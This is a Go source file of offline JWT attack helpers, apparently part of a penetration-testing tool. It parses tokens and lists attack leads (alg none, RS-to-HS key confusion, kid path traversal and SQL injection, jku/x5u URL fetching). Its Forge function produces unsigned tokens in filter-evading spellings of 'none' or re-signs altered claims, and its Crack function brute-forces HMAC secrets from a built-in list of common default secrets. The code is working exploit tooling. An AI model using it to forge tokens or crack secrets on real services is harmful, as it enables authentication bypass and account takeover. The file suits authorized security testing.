// Package offline holds the helpers of a tester that need no network: reading
// and rewriting JSON Web Tokens, testing a token's secret against a word
// list, naming the format of a hash, converting a payload between encodings,
// and finding secrets in files that were collected.
//
// Nothing here sends anything. The functions are pure, take their input as
// values or readers, and are bounded in what they read and how long they run.
package offline

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"hash"
	"sort"
	"strings"
	"time"
)

// MaxToken bounds the token that is read.
const MaxToken = 16 << 10

// JWT is a token taken apart. The segments are kept as they were sent: a
// signature covers the bytes of the first two, not their meaning.
type JWT struct {
	Header    map[string]any
	Claims    map[string]any
	header    string // first segment as sent
	payload   string // second segment as sent
	signature string // third segment as sent; "" when absent
}

func b64(raw []byte) string { return base64.RawURLEncoding.EncodeToString(raw) }

func unb64(seg string) ([]byte, error) {
	seg = strings.TrimRight(seg, "=")
	if raw, err := base64.RawURLEncoding.DecodeString(seg); err == nil {
		return raw, nil
	}
	// Some issuers use the standard alphabet.
	return base64.RawStdEncoding.DecodeString(seg)
}

// decodeObject reads a JSON object and keeps its numbers as written, so a
// timestamp survives being written out again.
func decodeObject(raw []byte) (map[string]any, error) {
	dec := json.NewDecoder(bytes.NewReader(raw))
	dec.UseNumber()
	var out map[string]any
	if err := dec.Decode(&out); err != nil {
		return nil, err
	}
	if out == nil {
		return nil, errors.New("not a JSON object")
	}
	return out, nil
}

// ParseJWT takes a token apart. A leading "Bearer " and surrounding white
// space are dropped.
func ParseJWT(token string) (*JWT, error) {
	token = strings.TrimSpace(token)
	if len(token) > 7 && strings.EqualFold(token[:7], "bearer ") {
		token = strings.TrimSpace(token[7:])
	}
	if len(token) > MaxToken {
		return nil, fmt.Errorf("the token is longer than %d bytes", MaxToken)
	}
	parts := strings.Split(token, ".")
	if len(parts) == 5 {
		return nil, errors.New("this is an encrypted token (JWE, five segments): its content cannot be read without the key")
	}
	if len(parts) != 2 && len(parts) != 3 {
		return nil, errors.New("not a JWT: expected header.payload.signature")
	}
	rawHeader, err := unb64(parts[0])
	if err != nil {
		return nil, errors.New("not a JWT: the header is not base64url")
	}
	header, err := decodeObject(rawHeader)
	if err != nil {
		return nil, errors.New("not a JWT: the header is not a JSON object")
	}
	rawPayload, err := unb64(parts[1])
	if err != nil {
		return nil, errors.New("not a JWT: the payload is not base64url")
	}
	claims, err := decodeObject(rawPayload)
	if err != nil {
		return nil, errors.New("the payload is not a JSON object (a signed blob that is not a set of claims)")
	}
	j := &JWT{Header: header, Claims: claims, header: parts[0], payload: parts[1]}
	if len(parts) == 3 {
		j.signature = parts[2]
	}
	return j, nil
}

// Algorithm returns the alg header as written.
func (j *JWT) Algorithm() string {
	alg, _ := j.Header["alg"].(string)
	return alg
}

func claimTime(v any) (time.Time, bool) {
	n, ok := v.(json.Number)
	if !ok {
		return time.Time{}, false
	}
	f, err := n.Float64()
	if err != nil || f <= 0 || f > 1e11 {
		return time.Time{}, false
	}
	return time.Unix(int64(f), 0).UTC(), true
}

// JWTReport is what a tester reads off a token.
type JWTReport struct {
	Algorithm        string            `json:"algorithm"`
	Header           map[string]any    `json:"header"`
	Claims           map[string]any    `json:"claims"`
	SignaturePresent bool              `json:"signature_present"`
	Times            map[string]string `json:"times,omitempty"`
	State            string            `json:"state,omitempty"` // "expired", "not yet valid", "valid by its times", "no expiry"
	// Tests lists what the token's form suggests testing. Each entry is a
	// lead, not a weakness that was observed.
	Tests []string `json:"tests"`
}

var sensitiveClaims = []string{"password", "passwd", "pwd", "secret", "ssn", "credit", "card", "token", "apikey", "api_key", "private"}

// Inspect reads the token against the time now.
func (j *JWT) Inspect(now time.Time) JWTReport {
	r := JWTReport{Algorithm: j.Algorithm(), Header: j.Header, Claims: j.Claims, SignaturePresent: j.signature != "", Times: map[string]string{}}
	for _, name := range []string{"iat", "nbf", "exp"} {
		if at, ok := claimTime(j.Claims[name]); ok {
			r.Times[name] = at.Format(time.RFC3339)
		}
	}
	exp, hasExp := claimTime(j.Claims["exp"])
	nbf, hasNbf := claimTime(j.Claims["nbf"])
	switch {
	case hasExp && now.After(exp):
		r.State = "expired"
	case hasNbf && now.Before(nbf):
		r.State = "not yet valid"
	case hasExp:
		r.State = "valid by its times"
	default:
		r.State = "no expiry"
	}

	alg := strings.ToUpper(r.Algorithm)
	switch {
	case alg == "NONE" || alg == "":
		r.Tests = append(r.Tests, "The token is unsigned (alg none). If the server accepts it as it is, every claim can be changed: use action forge with set_claims.")
	case strings.HasPrefix(alg, "HS"):
		r.Tests = append(r.Tests, "Signed with a shared secret ("+r.Algorithm+"). Test the secret against a word list offline (action crack); a secret that is found signs any token (action forge with secret).")
		r.Tests = append(r.Tests, "Test whether the server accepts the token without a signature (action forge, mode none).")
	case strings.HasPrefix(alg, "RS") || strings.HasPrefix(alg, "ES") || strings.HasPrefix(alg, "PS") || alg == "EDDSA":
		r.Tests = append(r.Tests, "Signed with a private key ("+r.Algorithm+"). Test whether the server accepts the token without a signature (action forge, mode none).")
		r.Tests = append(r.Tests, "Test key confusion: if the server's public key is known (a JWKS endpoint, the TLS certificate), sign with HS256 using that public key in PEM form as the secret (action forge with secret).")
	}
	if _, ok := j.Header["kid"]; ok {
		r.Tests = append(r.Tests, "The header carries kid, which the server uses to find the key: test path traversal to a file of known content and SQL injection in kid (action forge with set_header).")
	}
	for _, name := range []string{"jku", "x5u"} {
		if _, ok := j.Header[name]; ok {
			r.Tests = append(r.Tests, "The header carries "+name+", a URL the server may fetch the key from: test whether it fetches from a URL you control (an OAST address shows the request).")
		}
	}
	for _, name := range []string{"jwk", "x5c"} {
		if _, ok := j.Header[name]; ok {
			r.Tests = append(r.Tests, "The header embeds a key ("+name+"): test whether the server trusts a key that the token itself supplies.")
		}
	}
	switch {
	case !hasExp:
		r.Tests = append(r.Tests, "The token has no exp claim: check whether it stays valid after logout and after a password change.")
	case r.State == "expired":
		r.Tests = append(r.Tests, "The token is expired: check whether the server still accepts it.")
	case exp.Sub(now) > 30*24*time.Hour:
		r.Tests = append(r.Tests, fmt.Sprintf("The token is valid for another %d days: check whether it can be revoked.", int(exp.Sub(now).Hours()/24)))
	}
	var sensitive []string
	for name := range j.Claims {
		lower := strings.ToLower(name)
		for _, word := range sensitiveClaims {
			if strings.Contains(lower, word) {
				sensitive = append(sensitive, name)
				break
			}
		}
	}
	if len(sensitive) > 0 {
		sort.Strings(sensitive)
		r.Tests = append(r.Tests, "Claims that may hold sensitive data, readable by anyone who holds the token: "+strings.Join(sensitive, ", ")+".")
	}
	return r
}

// Forged is one rewritten token.
type Forged struct {
	Label string `json:"label"`
	Token string `json:"token"`
}

// Forge modes.
const (
	ForgeNone = "none" // unsigned, in the spellings of "none" that filters miss
	ForgeHMAC = "hmac" // signed with a secret the caller holds
)

// ForgeOptions says how to rewrite a token.
type ForgeOptions struct {
	Mode      string
	SetClaims map[string]any // merged into the claims; a null value removes the claim
	SetHeader map[string]any // merged into the header; a null value removes the field
	Secret    []byte         // ForgeHMAC: the secret, or a public key in PEM form for key confusion
	Algorithm string         // ForgeHMAC: HS256 (default), HS384 or HS512
}

func merged(base, changes map[string]any) map[string]any {
	out := make(map[string]any, len(base)+len(changes))
	for k, v := range base {
		out[k] = v
	}
	for k, v := range changes {
		if v == nil {
			delete(out, k)
			continue
		}
		out[k] = v
	}
	return out
}

func encodeObject(v map[string]any) (string, error) {
	var buf bytes.Buffer
	enc := json.NewEncoder(&buf)
	enc.SetEscapeHTML(false)
	if err := enc.Encode(v); err != nil {
		return "", err
	}
	return b64(bytes.TrimRight(buf.Bytes(), "\n")), nil
}

func hmacFor(alg string) (func() hash.Hash, bool) {
	switch strings.ToUpper(alg) {
	case "HS256":
		return sha256.New, true
	case "HS384":
		return sha512.New384, true
	case "HS512":
		return sha512.New, true
	}
	return nil, false
}

// Forge rewrites the token. The payload segment is kept byte for byte unless
// claims are changed, so a token that is only re-signed differs from the
// original in nothing but the header and the signature.
func (j *JWT) Forge(o ForgeOptions) ([]Forged, error) {
	payload := j.payload
	if len(o.SetClaims) > 0 {
		seg, err := encodeObject(merged(j.Claims, o.SetClaims))
		if err != nil {
			return nil, fmt.Errorf("the claims cannot be written as JSON: %w", err)
		}
		payload = seg
	}
	header := func(alg string) (string, error) {
		h := merged(j.Header, o.SetHeader)
		h["alg"] = alg
		return encodeObject(h)
	}
	switch o.Mode {
	case ForgeNone:
		var out []Forged
		for _, alg := range []string{"none", "None", "NONE", "nOnE"} {
			seg, err := header(alg)
			if err != nil {
				return nil, fmt.Errorf("the header cannot be written as JSON: %w", err)
			}
			out = append(out, Forged{Label: "alg " + alg + ", no signature", Token: seg + "." + payload + "."})
		}
		if j.signature != "" {
			out = append(out, Forged{Label: "alg none, original signature kept", Token: strings.TrimSuffix(out[0].Token, ".") + "." + j.signature})
		}
		return out, nil
	case ForgeHMAC:
		if len(o.Secret) == 0 {
			return nil, errors.New("mode hmac needs the secret")
		}
		alg := strings.ToUpper(strings.TrimSpace(o.Algorithm))
		if alg == "" {
			alg = "HS256"
		}
		newHash, ok := hmacFor(alg)
		if !ok {
			return nil, errors.New("algorithm must be HS256, HS384 or HS512")
		}
		seg, err := header(alg)
		if err != nil {
			return nil, fmt.Errorf("the header cannot be written as JSON: %w", err)
		}
		mac := hmac.New(newHash, o.Secret)
		mac.Write([]byte(seg + "." + payload))
		return []Forged{{Label: alg + " signed with the given secret", Token: seg + "." + payload + "." + b64(mac.Sum(nil))}}, nil
	}
	return nil, errors.New("mode must be none or hmac")
}

// CommonJWTSecrets are secrets that appear in tutorials, framework defaults
// and sample configurations. They are tried before any word list.
var CommonJWTSecrets = []string{
	"secret", "secretkey", "secret_key", "secret-key", "jwtsecret", "jwt_secret", "jwt-secret", "jwt", "jwtkey", "jwt_key",
	"your-256-bit-secret", "your-384-bit-secret", "your-512-bit-secret", "your-secret-key", "your_secret_key", "yoursecretkey",
	"mysecret", "my_secret", "my-secret", "mysecretkey", "my_secret_key", "supersecret", "super_secret", "super-secret", "topsecret",
	"changeme", "changeit", "change_me", "password", "password123", "passw0rd", "admin", "administrator", "root", "test", "testing",
	"example", "default", "key", "private", "privatekey", "token", "auth", "authsecret", "signingkey", "signing_key", "shhhhh",
	"s3cr3t", "123456", "12345678", "123456789", "qwerty", "letmein", "hello", "development", "dev", "prod", "production",
	"SECRET", "SECRET_KEY", "JWT_SECRET", "JWT_SECRET_KEY", "AllYourBase", "keyboard cat", "node", "express",
	"ThisIsMySecretKey", "thisisasecret", "notsosecret", "access_token_secret", "refresh_token_secret",
	"", // some libraries accept an empty secret
}

// Words yields candidate words one at a time.
type Words interface {
	// Next returns the next word and true, or false when there are no more.
	Next() (string, bool)
}

// SliceWords yields the words of a slice.
type SliceWords struct {
	Words []string
	at    int
}

// Next implements Words.
func (s *SliceWords) Next() (string, bool) {
	if s.at >= len(s.Words) {
		return "", false
	}
	s.at++
	return s.Words[s.at-1], true
}

// CrackResult is the outcome of testing words against a token's signature.
type CrackResult struct {
	Found   bool   `json:"found"`
	Secret  string `json:"secret,omitempty"`
	Tested  int    `json:"tested"`
	Stopped string `json:"stopped,omitempty"` // why the search ended early: "time", "limit" or ""
}

// Crack tests words as the HMAC secret of the token. It stops at the first
// match, when the context ends, or after limit words (0 means no limit).
func (j *JWT) Crack(ctx context.Context, words Words, limit int) (CrackResult, error) {
	var res CrackResult
	newHash, ok := hmacFor(j.Algorithm())
	if !ok {
		return res, fmt.Errorf("alg %q is not an HMAC algorithm: only HS256, HS384 and HS512 have a secret that can be tested offline", j.Algorithm())
	}
	if j.signature == "" {
		return res, errors.New("the token has no signature to test against")
	}
	want, err := unb64(j.signature)
	if err != nil {
		return res, errors.New("the signature is not base64url")
	}
	signed := []byte(j.header + "." + j.payload)
	for {
		if res.Tested&0x3ff == 0 && ctx.Err() != nil {
			res.Stopped = "time"
			return res, nil
		}
		if limit > 0 && res.Tested >= limit {
			res.Stopped = "limit"
			return res, nil
		}
		word, more := words.Next()
		if !more {
			return res, nil
		}
		res.Tested++
		mac := hmac.New(newHash, []byte(word))
		mac.Write(signed)
		if hmac.Equal(mac.Sum(nil), want) {
			res.Found, res.Secret = true, word
			return res, nil
		}
	}
}
